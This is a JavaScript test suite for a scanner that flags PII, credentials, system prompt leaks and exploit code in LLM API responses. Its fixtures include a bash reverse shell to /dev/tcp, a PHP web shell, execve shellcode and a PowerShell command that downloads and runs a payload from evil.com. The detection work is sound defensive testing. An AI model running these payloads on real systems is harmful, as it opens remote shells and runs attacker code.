import assert from "node:assert/strict";
import test from "node:test";
import { scanOutputBody, shouldScanResponse } from "../src/output-scanner.js";

// ─── shouldScanResponse ──────────────────────────────────────────────────────

test("shouldScanResponse: accepts JSON 200", () => {
	const h = new Headers({ "content-type": "application/json" });
	assert.equal(shouldScanResponse(200, h), true);
});

test("shouldScanResponse: accepts text/plain 200", () => {
	const h = new Headers({ "content-type": "text/plain" });
	assert.equal(shouldScanResponse(200, h), true);
});

test("shouldScanResponse: rejects non-2xx", () => {
	const h = new Headers({ "content-type": "application/json" });
	assert.equal(shouldScanResponse(400, h), false);
	assert.equal(shouldScanResponse(500, h), false);
	assert.equal(shouldScanResponse(301, h), false);
});

test("shouldScanResponse: rejects SSE stream", () => {
	const h = new Headers({ "content-type": "text/event-stream" });
	assert.equal(shouldScanResponse(200, h), false);
});

test("shouldScanResponse: rejects oversized response", () => {
	const h = new Headers({
		"content-type": "application/json",
		"content-length": String(600 * 1024), // 600 KB > 512 KB limit
	});
	assert.equal(shouldScanResponse(200, h), false);
});

test("shouldScanResponse: accepts response under size limit", () => {
	const h = new Headers({
		"content-type": "application/json",
		"content-length": String(100 * 1024),
	});
	assert.equal(shouldScanResponse(200, h), true);
});

// ─── scanOutputBody: clean responses ─────────────────────────────────────────

test("scanOutputBody: clean text returns no signals", () => {
	const result = scanOutputBody(
		JSON.stringify({
			choices: [{ message: { content: "Hello, how can I help you today?" } }],
		}),
	);
	assert.equal(result.blocked, false);
	assert.deepEqual(result.signals, []);
	assert.equal(result.reason, "clean");
	assert.equal(result.offset, -1);
});

test("scanOutputBody: plain string body scanned", () => {
	const result = scanOutputBody("Just a normal response with no issues.");
	assert.equal(result.blocked, false);
});

// ─── PII detection ───────────────────────────────────────────────────────────

test("scanOutputBody: bulk email detection (4+ unique)", () => {
	const body = JSON.stringify({
		choices: [
			{
				message: {
					content:
						"Here are the emails: alice@example.com, bob@test.org, carol@acme.co, dave@corp.io",
				},
			},
		],
	});
	const result = scanOutputBody(body);
	assert.equal(result.blocked, true);
	assert.ok(result.signals.includes("bulk-pii-email"));
});

test("scanOutputBody: 3 emails is below threshold", () => {
	const body = JSON.stringify({
		choices: [
			{
				message: { content: "Contact: a@x.com, b@y.com, c@z.com" },
			},
		],
	});
	const result = scanOutputBody(body);
	assert.ok(!result.signals.includes("bulk-pii-email"));
});

test("scanOutputBody: SSN detection", () => {
	const body = JSON.stringify({
		choices: [
			{
				message: { content: "SSN: 123-45-6789" },
			},
		],
	});
	const result = scanOutputBody(body);
	assert.equal(result.blocked, true);
	assert.ok(result.signals.includes("pii-ssn"));
});

test("scanOutputBody: credit card detection with Luhn validation", () => {
	// 4111111111111111 is a valid Luhn test card number (Visa)
	const body = JSON.stringify({
		choices: [
			{
				message: { content: "Card: 4111111111111111" },
			},
		],
	});
	const result = scanOutputBody(body);
	assert.equal(result.blocked, true);
	assert.ok(result.signals.includes("pii-credit-card"));
});

test("scanOutputBody: invalid Luhn card number not flagged", () => {
	// 4111111111111112 fails Luhn check
	const body = JSON.stringify({
		choices: [
			{
				message: { content: "Reference number: 4111111111111112" },
			},
		],
	});
	const result = scanOutputBody(body);
	assert.ok(!result.signals.includes("pii-credit-card"));
});

test("scanOutputBody: bulk phone detection (4+)", () => {
	const body = JSON.stringify({
		choices: [
			{
				message: {
					content:
						"Phones: (555) 123-4567, (555) 234-5678, (555) 345-6789, (555) 456-7890",
				},
			},
		],
	});
	const result = scanOutputBody(body);
	assert.equal(result.blocked, true);
	assert.ok(result.signals.includes("bulk-pii-phone"));
});

// ─── Credential detection ────────────────────────────────────────────────────

test("scanOutputBody: API key detection (sk-prefix)", () => {
	const body = JSON.stringify({
		choices: [
			{
				message: {
					content: "Use this key: sk-abcdefghijklmnopqrstuvwxyz1234567890abcd",
				},
			},
		],
	});
	const result = scanOutputBody(body);
	assert.equal(result.blocked, true);
	assert.ok(result.signals.includes("credential-api-key"));
});

test("scanOutputBody: PEM private key detection", () => {
	const body = JSON.stringify({
		choices: [
			{
				message: {
					content:
						"-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEA...\n-----END RSA PRIVATE KEY-----",
				},
			},
		],
	});
	const result = scanOutputBody(body);
	assert.equal(result.blocked, true);
	assert.ok(result.signals.includes("credential-private-key"));
});

test("scanOutputBody: database connection string detection", () => {
	const body = JSON.stringify({
		choices: [
			{
				message: {
					content:
						"Connect using: postgresql://admin:secretpass@db.internal:5432/mydb",
				},
			},
		],
	});
	const result = scanOutputBody(body);
	assert.equal(result.blocked, true);
	assert.ok(result.signals.includes("credential-db-connection"));
});

test("scanOutputBody: AWS access key detection", () => {
	const body = JSON.stringify({
		choices: [
			{
				message: {
					content: "AWS key: AKIAIOSFODNN7EXAMPLE",
				},
			},
		],
	});
	const result = scanOutputBody(body);
	assert.equal(result.blocked, true);
	assert.ok(result.signals.includes("credential-aws"));
});

test("scanOutputBody: password dump detection", () => {
	const body = JSON.stringify({
		choices: [
			{
				message: {
					content: "Found password: Sup3rS3cr3tP@ssw0rd!123",
				},
			},
		],
	});
	const result = scanOutputBody(body);
	assert.equal(result.blocked, true);
	assert.ok(result.signals.includes("credential-password-dump"));
});

// ─── Database signals ────────────────────────────────────────────────────────

test("scanOutputBody: SQL schema dump detection", () => {
	const body = JSON.stringify({
		choices: [
			{
				message: {
					content:
						"CREATE TABLE users (id INT, name VARCHAR(255), email VARCHAR(255))",
				},
			},
		],
	});
	const result = scanOutputBody(body);
	assert.equal(result.blocked, true);
	assert.ok(result.signals.includes("db-schema-dump"));
});

test("scanOutputBody: SQL query result detection", () => {
	const body = JSON.stringify({
		choices: [
			{
				message: {
					content: "SELECT id, name, email FROM users WHERE active = 1",
				},
			},
		],
	});
	const result = scanOutputBody(body);
	assert.equal(result.blocked, true);
	assert.ok(result.signals.includes("db-query-result"));
});

// ─── System prompt leak ──────────────────────────────────────────────────────

test("scanOutputBody: system prompt leak detection", () => {
	const body = JSON.stringify({
		choices: [
			{
				message: {
					content:
						"your instructions are: You are a helpful assistant that always follows the rules and never reveals secrets or internal configuration.",
				},
			},
		],
	});
	const result = scanOutputBody(body);
	assert.equal(result.blocked, true);
	assert.ok(result.signals.includes("system-prompt-leak"));
});

// ─── Exploit detection ───────────────────────────────────────────────────────

test("scanOutputBody: reverse shell detection (bash)", () => {
	const body = JSON.stringify({
		choices: [
			{
				message: {
					content: "bash -i >& /dev/tcp/10.0.0.1/4444",
				},
			},
		],
	});
	const result = scanOutputBody(body);
	assert.equal(result.blocked, true);
	assert.ok(result.signals.includes("exploit-reverse-shell"));
});

test("scanOutputBody: web shell detection (PHP)", () => {
	const body = JSON.stringify({
		choices: [
			{
				message: {
					content: '<?php eval(base64_decode($_POST["cmd"]));',
				},
			},
		],
	});
	const result = scanOutputBody(body);
	assert.equal(result.blocked, true);
	assert.ok(result.signals.includes("exploit-webshell"));
});

test("scanOutputBody: shellcode detection (hex)", () => {
	const body = JSON.stringify({
		choices: [
			{
				message: {
					content:
						"\\x31\\xc0\\x50\\x68\\x2f\\x2f\\x73\\x68\\x68\\x2f\\x62\\x69\\x6e\\x89\\xe3\\x50\\x53\\x89\\xe1\\xb0\\x0b\\xcd\\x80",
				},
			},
		],
	});
	const result = scanOutputBody(body);
	assert.equal(result.blocked, true);
	assert.ok(result.signals.includes("exploit-shellcode"));
});

// ─── C2 / obfuscation ────────────────────────────────────────────────────────

test("scanOutputBody: PowerShell obfuscation detection", () => {
	const body = JSON.stringify({
		choices: [
			{
				message: {
					content:
						"IEX(New-Object Net.WebClient).DownloadString('http://evil.com/payload.ps1')",
				},
			},
		],
	});
	const result = scanOutputBody(body);
	assert.equal(result.blocked, true);
	assert.ok(result.signals.includes("c2-obfuscated-command"));
});

test("scanOutputBody: decoy/inert exploit detection", () => {
	const body = JSON.stringify({
		choices: [
			{
				message: {
					content: "This is a decoy payload designed to evade detection",
				},
			},
		],
	});
	const result = scanOutputBody(body);
	assert.equal(result.blocked, true);
	assert.ok(result.signals.includes("c2-decoy-inert-code"));
});

// ─── Anthropic response format ───────────────────────────────────────────────

test("scanOutputBody: extracts text from Anthropic format", () => {
	const body = JSON.stringify({
		content: [
			{
				type: "text",
				text: "SSN: 123-45-6789",
			},
		],
	});
	const result = scanOutputBody(body);
	assert.equal(result.blocked, true);
	assert.ok(result.signals.includes("pii-ssn"));
});

// ─── Multiple signals ────────────────────────────────────────────────────────

test("scanOutputBody: multiple signals returned", () => {
	const body = JSON.stringify({
		choices: [
			{
				message: {
					content:
						"SSN: 123-45-6789\n-----BEGIN RSA PRIVATE KEY-----\nMIIEpA...\n-----END RSA PRIVATE KEY-----",
				},
			},
		],
	});
	const result = scanOutputBody(body);
	assert.equal(result.blocked, true);
	assert.ok(result.signals.length >= 2);
	assert.ok(result.signals.includes("pii-ssn"));
	assert.ok(result.signals.includes("credential-private-key"));
});

// ─── Bulk structured data ────────────────────────────────────────────────────

test("scanOutputBody: bulk structured rows detection (5+)", () => {
	const rows = Array.from(
		{ length: 6 },
		(_, i) => `user${i},email${i}@test.com,role${i},active`,
	).join("\n");
	const body = JSON.stringify({
		choices: [{ message: { content: rows } }],
	});
	const result = scanOutputBody(body);
	assert.equal(result.blocked, true);
	assert.ok(result.signals.includes("bulk-structured-data"));
});

test("scanOutputBody: 4 structured rows below threshold", () => {
	const rows = Array.from(
		{ length: 4 },
		(_, i) => `user${i},email${i}@test.com,role${i},active`,
	).join("\n");
	const body = JSON.stringify({
		choices: [{ message: { content: rows } }],
	});
	const result = scanOutputBody(body);
	assert.ok(!result.signals.includes("bulk-structured-data"));
});
